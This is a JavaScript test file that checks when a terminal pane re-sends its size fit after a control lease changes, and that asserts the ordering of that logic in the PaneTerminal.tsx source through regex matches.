test("refitOnNewLease: a new lease with NO fit sent re-fits; a new lease with a fit already sent (under the previous lease) sends NOTHING (a take stays resize-free); the same lease never", () => {
  assert.equal(refitOnNewLease({ prev: 1, next: 2, fillHeld: true, fillSent: undefined }), true, "no fit was ever sent: send it now under lease 2");
  assert.equal(refitOnNewLease({ prev: 1, next: 2, fillHeld: true, fillSent: "119x40" }), false, "GUARD: the fit was applied under lease 1; the server's re-take spawns at the applied size");
  assert.equal(refitOnNewLease({ prev: 2, next: 2, fillHeld: true, fillSent: undefined }), false, "the same lease confirmed twice");
  assert.equal(refitOnNewLease({ prev: 1, next: 2, fillHeld: false, fillSent: undefined }), false, "fill is not held: the existing take path is untouched");
  assert.equal(refitOnNewLease({ prev: 1, next: undefined, fillHeld: true, fillSent: undefined }), false, "observe");
});

test("source: the resize key stays size-only (a take triggers no refit-driven resend), and the re-fit on a new lease reads fillHeld/fillSent BEFORE the existing resets", () => {
  const src = readFileSyncLease(new URL("PaneTerminal.tsx", import.meta.url), "utf8");
  assert.match(src, /const key = `\$\{cols\}x\$\{rows\}`;/);
  assert.doesNotMatch(src, /fillKey/);
  const read = src.indexOf("const refitNew = ");
  const reset = src.indexOf("if (fillOn.current && !L.fillHeld) { holdFill(true); L.fillSent = undefined;");
  const assign = src.indexOf('L.lease = m.mode === "control" ? m.lease : undefined;');
  assert.ok(read > 0 && reset > read && assign > reset, "the decision is made before the resets and before L.lease is overwritten");
  assert.match(src, /if \(refitNew\) \{ L\.fillWant = undefined; refitNow\.current\(\); \}/);
  assert.match(src, /L\.lease = m\.lease;\s*setHeld\(false\); setNotice\(undefined\);[\s\S]*?L\.fillSent = undefined;\s*L\.fillWant = undefined;\s*refitNow\.current\(\);\s*return;/, "the fill-ask branch is unchanged");
});
